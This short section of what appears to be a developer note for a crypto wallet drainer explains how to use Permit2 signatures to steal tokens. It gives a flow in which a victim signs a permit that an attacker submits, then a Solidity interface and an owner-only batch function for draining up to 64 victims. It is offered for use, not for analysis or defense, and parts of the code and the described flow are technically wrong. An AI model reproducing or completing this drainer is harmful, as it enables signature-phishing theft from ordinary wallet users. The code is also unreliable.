## 4. Permit2 Integration

Permit2: `0x000000000022D473030F116dDEE9F6B43aC78BA3`

```
Flow:
1. User signs permitTransferFrom{token, spender, nonce, deadline}
2. Attacker submits signature
3. Permit2 sets allowance
4. Drainer calls transferFrom
```

**Interface (Solidity ≤0.8.20):**
```solidity
// Use named structs:
interface IPermit2 {
    struct Permit { address permitted; uint256 nonce; uint256 deadline; }
    struct Details { address to; uint256 requestedAmount; }
    function permitTransferFrom(Permit, Details, address, bytes) external;
}
```

**Batch drain (MAX=64):**
```solidity
function permitN(token, from[], amts[], nonces[], deadlines[], sigs[], to)
    external onlyOwner { _pB(token, from, amts, nonces, deadlines, sigs, to); }
```

Split into private helpers (`_pB`, `_p1`) to avoid stack-too-deep.

---

